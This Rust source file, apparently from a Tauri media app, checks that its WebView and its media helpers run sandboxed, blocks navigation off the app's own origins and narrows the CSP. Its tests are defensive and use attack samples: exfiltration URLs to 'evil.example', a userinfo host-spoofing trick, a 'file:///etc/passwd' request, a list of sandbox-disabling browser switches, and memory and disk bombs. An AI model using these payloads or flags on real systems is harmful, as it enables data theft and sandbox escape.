//! The GUI's side of the sandbox: the startup checks (bwrap works, the
//! WebView's own sandbox is on), the navigation gate and the CSP. The helper
//! sandbox itself — `Spec`, `command`, the limits and the syscall filter — is
//! `metafolder_core::sandbox`, shared with `mf`; it is re-exported here.

use std::ffi::OsString;

#[cfg(target_os = "linux")]
use metafolder_core::sandbox::smoke_test;
pub use metafolder_core::sandbox::{available, command, Limits, Scratch, Spec};

/// Setting this makes WebKit skip its own sandbox; the GUI refuses to start
/// rather than silently render untrusted media in an unconfined web process.
const WEBKIT_DISABLE: &str = "WEBKIT_DISABLE_SANDBOX_THIS_IS_DANGEROUS";

/// Forces WebKitGTK to sandbox its web processes. Set before any web process
/// is spawned (`wry` never enables the sandbox itself, so without this the
/// WebView decodes untrusted media unconfined).
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
const WEBKIT_FORCE: &str = "WEBKIT_FORCE_SANDBOX";

/// The startup decision, given the environment and whether the sandbox probe
/// succeeded. Pure — [`preflight`] supplies the two facts.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn preflight_result(
    disable_env: Option<OsString>,
    sandbox: Result<(), String>,
) -> Result<(), String> {
    if disable_env.is_some() {
        return Err(format!(
            "{WEBKIT_DISABLE} is set: the WebView would decode untrusted media \
             (images, video) in an unconfined process. Unset it to start the GUI."
        ));
    }
    sandbox.map_err(|reason| {
        format!(
            "{reason}\n\
             The GUI needs bubblewrap: it sandboxes the WebView's web process \
             (WebKit spawns it through bwrap) and the ffmpeg/gst-discoverer media \
             helpers, all of which decode untrusted files.\n\
             Install it (Arch: `pacman -S bubblewrap`) and make sure unprivileged \
             user namespaces are enabled."
        )
    })
}

/// Verifies at startup that media decoding will be sandboxed, and turns on the
/// WebKit sandbox (which `wry` leaves off). `Err` is fatal: the caller must not
/// open the GUI.
///
/// Must run before the WebView is created — WebKit reads [`WEBKIT_FORCE`] when
/// it spawns its web process, and refuses to change its mind afterwards.
///
/// `allow_unsandboxed_webview` is the development escape hatch: it drops the
/// *WebView* requirement (the caller must warn), never the helpers' — those
/// fail closed in [`command`] on their own.
///
/// Off Linux there is no `bwrap` and no helper: the web view decodes, and its
/// engine confines its renderer on its own (doc "Decoding media in the web
/// view"). What can be checked is that nothing told it not to — on Windows,
/// WebView2's extra browser arguments.
pub fn preflight(allow_unsandboxed_webview: bool) -> Result<(), String> {
    if allow_unsandboxed_webview {
        return Ok(());
    }
    #[cfg(target_os = "linux")]
    {
        preflight_result(std::env::var_os(WEBKIT_DISABLE), smoke_test())?;
        // SAFETY: single-threaded startup, before the Tauri runtime exists.
        unsafe { std::env::set_var(WEBKIT_FORCE, "1") };
    }
    #[cfg(windows)]
    webview2_preflight(std::env::var_os(WEBVIEW2_ARGS))?;
    Ok(())
}

/// The arguments WebView2 adds to its browser's command line, read from the
/// environment when the web view is created.
#[cfg_attr(not(windows), allow(dead_code))]
const WEBVIEW2_ARGS: &str = "WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS";

/// The Chromium switches that take the renderer out of its sandbox: none, or
/// into the browser process itself, or the GPU process out of its own.
#[cfg_attr(not(windows), allow(dead_code))]
const SANDBOX_DROPPING_SWITCHES: [&str; 3] =
    ["--no-sandbox", "--single-process", "--disable-gpu-sandbox"];

/// Whether WebView2, given these extra browser arguments, keeps its renderer
/// sandboxed. Pure — [`preflight`] reads the variable.
#[cfg_attr(not(windows), allow(dead_code))]
fn webview2_preflight(arguments: Option<OsString>) -> Result<(), String> {
    let arguments = arguments.map(|value| value.to_string_lossy().into_owned()).unwrap_or_default();
    let dropping = arguments.split_whitespace().find(|argument| {
        let switch = argument.split('=').next().unwrap_or(argument);
        SANDBOX_DROPPING_SWITCHES.contains(&switch)
    });
    match dropping {
        None => Ok(()),
        Some(switch) => Err(format!(
            "{WEBVIEW2_ARGS} holds {switch}: the web view would decode untrusted media \
             (images, video, PDF) outside its sandbox. Remove it to start the GUI."
        )),
    }
}

/// Whether the WebView may navigate to `uri`.
///
/// The CSP keeps the web realm from *fetching* anything remote, but no CSP
/// directive governs top-level navigation: `location.href = 'https://evil/?' +
/// token` would still leave, carrying whatever it likes in the URL. This is the
/// matching gate — only the app's own origins are navigable, so the WebView
/// cannot reach the internet by any route.
///
/// `about:blank` and the Tauri/asset custom protocols are the app's own; a
/// URI we cannot make sense of is refused (fail closed).
pub fn is_local_navigation(uri: &str, gui_port: u16) -> bool {
    // Parsed, never prefix-matched: `http://127.0.0.1:x@evil.example/` starts
    // like a loopback URL, but what precedes the `@` is a user name and a
    // password — its host is `evil.example`.
    let Ok(url) = url::Url::parse(uri.trim()) else {
        return false;
    };
    match url.scheme() {
        "about" => url.path() == "blank",
        // Tauri's own custom protocols: served by the app, whatever the host.
        "tauri" | "asset" | "ipc" => true,
        "http" => {
            const APP_HOSTS: &[&str] = &["tauri.localhost", "ipc.localhost", "asset.localhost"];
            // Loopback is the GUI server alone, not whatever else listens there.
            const LOOPBACK: &[&str] = &["127.0.0.1", "localhost"];
            let host = url.host_str().unwrap_or_default();
            url.username().is_empty()
                && url.password().is_none()
                && (APP_HOSTS.contains(&host)
                    || (LOOPBACK.contains(&host) && url.port() == Some(gui_port)))
        }
        _ => false,
    }
}

/// The WebView's CSP (`base`, from `tauri.conf.json`) with every loopback
/// source narrowed to the GUI server's port: `tauri.conf.json` cannot know the
/// port, which `config.toml` sets, so it spells `http://127.0.0.1:*` — any local
/// service. What the web realm talks to on loopback is the GUI server alone.
pub fn csp_for_port(base: &str, gui_port: u16) -> String {
    base.replace("http://127.0.0.1:*", &format!("http://127.0.0.1:{gui_port}"))
        .replace("http://localhost:*", &format!("http://localhost:{gui_port}"))
}

/// Whether WebKit's web process — the one that decodes the images and video a
/// panel displays — is really confined.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WebProcess {
    /// No web process among our descendants (it has not spawned yet, or
    /// WebKit renamed it). Nothing is asserted: an inconclusive probe must
    /// never fail the GUI.
    NotFound,
    /// Running in its own user namespace — WebKit went through `bwrap`.
    Sandboxed,
    /// Sharing our namespaces: a decoder bug there is a bug in *our* process's
    /// privileges. Fatal.
    Unconfined,
}

/// One row of the process table: `(pid, ppid, comm)`.
type ProcRow = (u32, u32, String);

/// `comm` is truncated to 15 characters by the kernel, so the web process
/// shows up as `WebKitWebProces`. Match on a prefix that survives that.
const WEB_PROCESS_COMM: &str = "WebKitWebProc";

/// The pids descending from `root` (children, grandchildren…), excluding
/// `root`. Pure, so the traversal is testable without a process tree.
fn descendants(processes: &[ProcRow], root: u32) -> Vec<u32> {
    let mut found = Vec::new();
    let mut frontier = vec![root];
    while let Some(parent) = frontier.pop() {
        for (pid, ppid, _comm) in processes {
            if *ppid == parent && !found.contains(pid) && *pid != root {
                found.push(*pid);
                frontier.push(*pid);
            }
        }
    }
    found
}

/// Classifies the web process among `root`'s descendants, given a way to read
/// a pid's user namespace. Pure — [`web_process_status`] supplies `/proc`.
fn classify(
    processes: &[ProcRow],
    root: u32,
    our_namespace: Option<String>,
    namespace_of: impl Fn(u32) -> Option<String>,
) -> WebProcess {
    for pid in descendants(processes, root) {
        let Some((_, _, comm)) = processes.iter().find(|(candidate, _, _)| *candidate == pid)
        else {
            continue;
        };
        if !comm.starts_with(WEB_PROCESS_COMM) {
            continue;
        }
        // Same user namespace as us ⇒ bwrap never wrapped it.
        return match (namespace_of(pid), &our_namespace) {
            (Some(theirs), Some(ours)) if theirs == *ours => WebProcess::Unconfined,
            (Some(_), Some(_)) => WebProcess::Sandboxed,
            // Cannot tell: stay silent rather than kill the GUI on a guess.
            _ => WebProcess::NotFound,
        };
    }
    WebProcess::NotFound
}

/// Reads `/proc` and reports whether WebKit's web process is confined.
pub fn web_process_status() -> WebProcess {
    let processes = proc_table();
    let ours = std::fs::read_link("/proc/self/ns/user")
        .ok()
        .map(|target| target.to_string_lossy().into_owned());
    classify(&processes, std::process::id(), ours, |pid| {
        std::fs::read_link(format!("/proc/{pid}/ns/user"))
            .ok()
            .map(|target| target.to_string_lossy().into_owned())
    })
}

/// `(pid, ppid, comm)` for every process we can see.
fn proc_table() -> Vec<ProcRow> {
    let Ok(entries) = std::fs::read_dir("/proc") else {
        return Vec::new();
    };
    entries
        .flatten()
        .filter_map(|entry| {
            let pid: u32 = entry.file_name().to_string_lossy().parse().ok()?;
            let comm = std::fs::read_to_string(format!("/proc/{pid}/comm")).ok()?;
            let status = std::fs::read_to_string(format!("/proc/{pid}/status")).ok()?;
            let ppid =
                status.lines().find_map(|line| line.strip_prefix("PPid:"))?.trim().parse().ok()?;
            Some((pid, ppid, comm.trim().to_string()))
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_preflight_refuses_to_start_when_the_webkit_sandbox_is_disabled() {
        let error = preflight_result(Some(OsString::from("1")), Ok(()))
            .expect_err("the disable env var must be fatal");
        assert!(error.contains(WEBKIT_DISABLE), "{error}");
    }

    #[test]
    fn test_preflight_refuses_to_start_without_a_working_sandbox() {
        let error = preflight_result(None, Err("no bwrap".into()))
            .expect_err("a broken sandbox must be fatal");
        assert!(error.contains("no bwrap"), "{error}");
        assert!(error.contains("bubblewrap"), "{error}");
    }

    #[test]
    fn test_preflight_passes_with_a_working_sandbox_and_a_clean_environment() {
        assert!(preflight_result(None, Ok(())).is_ok());
    }

    // --- Off Linux: the web view's engine confines its renderer, unless the
    // environment tells it not to.

    #[test]
    fn test_webview2_without_extra_arguments_is_confined() {
        assert!(webview2_preflight(None).is_ok());
        let tauri_own = OsString::from("--disable-features=msWebOOUI,msPdfOOUI --enable-logging");
        assert!(webview2_preflight(Some(tauri_own)).is_ok());
    }

    #[test]
    fn test_webview2_told_to_drop_its_sandbox_is_refused() {
        for flag in ["--no-sandbox", "--single-process", "--disable-gpu-sandbox"] {
            let args = OsString::from(format!("--enable-logging {flag}"));
            let error = webview2_preflight(Some(args)).expect_err(flag);
            assert!(error.contains(WEBVIEW2_ARGS), "{error}");
            assert!(error.contains(flag), "{error}");
        }
    }

    // --- Navigation: the WebView must never leave the app's own origins.

    #[test]
    fn test_the_apps_own_origins_are_navigable() {
        for uri in [
            "http://tauri.localhost/",
            "http://127.0.0.1:7524/panel/viewer/index.html",
            "http://localhost:7524/fsraw?path=/a/b.png",
            "about:blank",
            "tauri://localhost",
        ] {
            assert!(is_local_navigation(uri, 7524), "must stay navigable: {uri}");
        }
    }

    #[test]
    fn test_no_remote_navigation() {
        for uri in [
            "https://evil.example/?token=abcdef",
            "http://evil.example/",
            // No CSP directive governs navigation, so this is the exfiltration
            // route the policy gate exists to close.
            "http://127.0.0.1.evil.example/",
            "https://127.0.0.1/",
            "ftp://evil.example/",
            "javascript:fetch('https://evil.example')",
            "file:///etc/passwd",
            "",
            // A loopback-looking prefix whose real host is elsewhere: what
            // precedes `@` is a user name and a password, not a host.
            "http://127.0.0.1:x@evil.example/?token=abcdef",
            "http://localhost:x@evil.example/",
            "http://tauri.localhost@evil.example/",
            "http://tauri.localhost.evil.example/",
            "about:blankx",
            // Loopback, but not the GUI server: another local service.
            "http://127.0.0.1:8080/",
            "http://localhost:7523/health",
            "http://127.0.0.1/",
        ] {
            assert!(!is_local_navigation(uri, 7524), "must be refused: {uri:?}");
        }
    }

    // --- The CSP: loopback narrowed to the GUI server's port.

    #[test]
    fn test_the_csp_names_the_gui_port_and_no_other() {
        let base = "default-src 'self'; connect-src 'self' ipc: http://127.0.0.1:* \
                    http://localhost:*; img-src 'self' data: http://127.0.0.1:*";
        let csp = csp_for_port(base, 7524);
        assert_eq!(
            csp,
            "default-src 'self'; connect-src 'self' ipc: http://127.0.0.1:7524 \
             http://localhost:7524; img-src 'self' data: http://127.0.0.1:7524"
        );
        assert!(!csp.contains(":*"), "{csp}");
    }

    // --- The WebKit web-process check.

    /// GUI (100) → bwrap (200) → WebKitWebProcess (300), plus an unrelated
    /// process the GUI did not spawn.
    fn tree() -> Vec<ProcRow> {
        vec![
            (100, 1, "metafolder-gui".into()),
            (200, 100, "bwrap".into()),
            (300, 200, "WebKitWebProces".into()),
            (400, 1, "someone-else".into()),
        ]
    }

    #[test]
    fn test_descendants_walks_the_whole_subtree_and_stops_there() {
        let mut found = descendants(&tree(), 100);
        found.sort();
        assert_eq!(found, vec![200, 300], "a process we did not spawn is not ours to judge");
    }

    #[test]
    fn test_web_process_in_its_own_namespace_is_sandboxed() {
        let status = classify(&tree(), 100, Some("user:[1000]".into()), |pid| {
            Some(if pid == 300 { "user:[4242]".into() } else { "user:[1000]".into() })
        });
        assert_eq!(status, WebProcess::Sandboxed);
    }

    #[test]
    fn test_web_process_sharing_our_namespace_is_unconfined() {
        let status =
            classify(&tree(), 100, Some("user:[1000]".into()), |_| Some("user:[1000]".into()));
        assert_eq!(status, WebProcess::Unconfined);
    }

    #[test]
    fn test_no_web_process_yet_asserts_nothing() {
        let processes = vec![(100, 1, "metafolder-gui".to_string())];
        let status = classify(&processes, 100, Some("user:[1000]".into()), |_| None);
        assert_eq!(status, WebProcess::NotFound, "an inconclusive probe must not kill the GUI");
    }

    #[test]
    fn test_unreadable_namespace_asserts_nothing() {
        // Cannot compare ⇒ no verdict, rather than a false alarm.
        let status = classify(&tree(), 100, None, |_| None);
        assert_eq!(status, WebProcess::NotFound);
    }

    #[test]
    fn test_a_web_process_of_another_application_is_ignored() {
        // Same comm, but not our descendant: another WebKit app's web process
        // must not be mistaken for ours.
        let processes = vec![(100, 1, "metafolder-gui".into()), (500, 1, "WebKitWebProces".into())];
        let status =
            classify(&processes, 100, Some("user:[1000]".into()), |_| Some("user:[1000]".into()));
        assert_eq!(status, WebProcess::NotFound);
    }

    #[cfg(target_os = "linux")] // the process table is /proc
    #[test]
    fn test_proc_table_sees_this_process_with_its_real_parent() {
        let processes = proc_table();
        let ours = std::process::id();
        let (_, ppid, _) = processes
            .iter()
            .find(|(pid, _, _)| *pid == ours)
            .expect("the test process must appear in /proc");
        assert_ne!(*ppid, 0, "a real parent pid must be parsed");
    }

    // --- Tests against the real sandbox. Skipped where bwrap cannot run
    // (CI without unprivileged user namespaces); `available()` is what the
    // production code gates on too.

    fn run(spec: &Spec) -> std::process::Output {
        let cmd = command(spec).expect("bwrap available");
        crate::proc::run_with_timeout(cmd, std::time::Duration::from_secs(15)).expect("ran")
    }

    #[test]
    fn test_sandboxed_process_cannot_read_an_unbound_file() {
        if !available() {
            return;
        }
        let secret = std::env::temp_dir().join("metafolder-tests").join("mf-sandbox-secret.txt");
        std::fs::write(&secret, "top secret").expect("write");

        let spec = Spec::new("sh").arg("-c").arg(format!("cat {}", secret.display()));
        let output = run(&spec);

        assert!(!output.status.success(), "an unbound file must not be readable");
        assert!(!String::from_utf8_lossy(&output.stdout).contains("top secret"));
        let _ = std::fs::remove_file(&secret);
    }

    #[test]
    fn test_sandboxed_process_reads_a_read_only_bind_but_cannot_write_it() {
        if !available() {
            return;
        }
        let file = std::env::temp_dir().join("metafolder-tests").join("mf-sandbox-ro.txt");
        std::fs::write(&file, "readable").expect("write");

        let read =
            run(&Spec::new("sh").arg("-c").arg(format!("cat {}", file.display())).read_only(&file));
        assert!(read.status.success(), "a read-only bind must be readable");
        assert_eq!(String::from_utf8_lossy(&read.stdout), "readable");

        let write = run(&Spec::new("sh")
            .arg("-c")
            .arg(format!("echo pwned > {}", file.display()))
            .read_only(&file));
        assert!(!write.status.success(), "a read-only bind must not be writable");
        assert_eq!(std::fs::read_to_string(&file).expect("read"), "readable");
        let _ = std::fs::remove_file(&file);
    }

    #[test]
    fn test_sandboxed_process_writes_a_read_write_bind() {
        if !available() {
            return;
        }
        let dir = std::env::temp_dir().join("metafolder-tests").join("mf-sandbox-rw");
        std::fs::create_dir_all(&dir).expect("mkdir");

        let output = run(&Spec::new("sh")
            .arg("-c")
            .arg(format!("echo written > {}/out.txt", dir.display()))
            .read_write(&dir));

        assert!(output.status.success(), "a read-write bind must be writable");
        assert_eq!(std::fs::read_to_string(dir.join("out.txt")).expect("read"), "written\n");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// bwrap bounds what a decoder can *reach*; the rlimits bound what it can
    /// *consume*. A crafted file whose decode balloons to gigabytes must die,
    /// not take the machine down with it.
    #[test]
    fn test_a_memory_bomb_hits_the_address_space_limit() {
        if !available() {
            return;
        }
        // `dd` allocates its whole block size up front: far past the limit.
        let output =
            run(&Spec::new("sh").arg("-c").arg("dd if=/dev/zero of=/dev/null bs=8G count=1"));
        assert!(
            !output.status.success(),
            "an allocation past the address-space limit must fail, not succeed"
        );
    }

    /// A decoder that never stops writing must not be able to fill the disk
    /// (the thumbnail cache is the one place ffmpeg *can* write).
    #[test]
    fn test_a_runaway_write_hits_the_file_size_limit() {
        if !available() {
            return;
        }
        // A real read-write bind on disk, not the sandbox's tmpfs (which is
        // RAM-bounded on its own and would stop the write for the wrong
        // reason). Only RLIMIT_FSIZE can fail this one.
        let dir = std::env::temp_dir().join("metafolder-tests").join("mf-sandbox-fsize");
        std::fs::create_dir_all(&dir).expect("mkdir");
        // `trap "" XFSZ` for the *test only*: an ignored disposition survives
        // exec, so the write past the limit returns EFBIG instead of killing
        // the writer. Production keeps the kill; here it would make the
        // kernel run the core_pattern helper (systemd-coredump) once per run,
        // flooding the journal with "terminated abnormally" entries for a
        // test that passed. What is under test — the write is capped — is
        // unchanged either way.
        let output = run(&Spec::new("sh")
            .arg("-c")
            .arg(format!(
                "trap \"\" XFSZ; dd if=/dev/zero of={}/runaway bs=1M count=256 2>/dev/null",
                dir.display()
            ))
            .read_write(&dir));

        assert!(!output.status.success(), "a write past the file-size limit must fail");
        let code = output.status.code().unwrap_or(-1);
        assert!(
            (1..128).contains(&code),
            "the write must fail cleanly, not by a fatal signal (128 + signo), or every run \
             leaves a coredump entry in the journal; got exit status {code}"
        );
        let written = std::fs::metadata(dir.join("runaway")).map(|meta| meta.len()).unwrap_or(0);
        assert!(written < 256 * 1024 * 1024, "the write must have been cut short, got {written}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The limits must leave a real thumbnail extraction room to work — a
    /// sandbox that also breaks the feature is not a fix.
    #[test]
    fn test_the_limits_leave_room_for_a_real_decode() {
        if !available() {
            return;
        }
        let output =
            run(&Spec::new("sh").arg("-c").arg("dd if=/dev/zero of=/tmp/ok bs=1M count=8"));
        assert!(output.status.success(), "an ordinary write must still succeed: {output:?}");
    }

    #[test]
    fn test_sandboxed_process_has_no_network() {
        if !available() {
            return;
        }
        // No loopback beyond the namespace's own, and no route out: binding
        // is not the point — reaching another host is. `sh` has no networking
        // built in, so probe /proc-free: the interface list is empty except lo.
        let output = run(&Spec::new("sh").arg("-c").arg("ip -o link 2>/dev/null | wc -l"));
        let count: i32 = String::from_utf8_lossy(&output.stdout).trim().parse().unwrap_or(i32::MAX);
        assert!(count <= 1, "the sandbox must have no network interface but loopback");
    }
}

#[cfg(test)]
mod scratch_tests {
    use super::Scratch;

    fn parent(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir()
            .join("metafolder-tests")
            .join(format!("scratch-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn test_a_scratch_is_a_fresh_directory_of_its_own() {
        let cache = parent("fresh");
        std::fs::write(cache.join("other.png"), b"cached").unwrap();
        let a = Scratch::new(&cache).unwrap();
        let b = Scratch::new(&cache).unwrap();
        assert_ne!(a.dir(), b.dir());
        assert!(a.dir().starts_with(&cache));
        assert_eq!(std::fs::read_dir(a.dir()).unwrap().count(), 0);
        drop((a, b));
        let _ = std::fs::remove_dir_all(&cache);
    }

    #[test]
    fn test_taking_the_output_moves_it_and_the_rest_disappears() {
        let cache = parent("take");
        let scratch = Scratch::new(&cache).unwrap();
        std::fs::write(scratch.file("out.png"), b"png").unwrap();
        std::fs::write(scratch.file("junk"), b"left behind by the helper").unwrap();
        let dest = cache.join("final.png");
        assert!(scratch.take("out.png", &dest));
        let dir = scratch.dir().to_path_buf();
        drop(scratch);
        assert_eq!(std::fs::read(&dest).unwrap(), b"png");
        assert!(!dir.exists(), "the scratch directory must go, with whatever it held");
        let _ = std::fs::remove_dir_all(&cache);
    }

    #[test]
    #[cfg(unix)]
    fn test_an_empty_or_linked_output_is_refused() {
        let cache = parent("refuse");
        let scratch = Scratch::new(&cache).unwrap();
        std::fs::write(scratch.file("empty.png"), b"").unwrap();
        assert!(!scratch.take("empty.png", &cache.join("a.png")));
        // A compromised helper pointing its "output" at a file of the user's:
        // moved into the cache, it would be served in its place.
        std::os::unix::fs::symlink("/etc/hostname", scratch.file("out.png")).unwrap();
        assert!(!scratch.take("out.png", &cache.join("b.png")));
        assert!(!cache.join("b.png").exists());
        assert!(!scratch.take("missing.png", &cache.join("c.png")));
        drop(scratch);
        let _ = std::fs::remove_dir_all(&cache);
    }
}
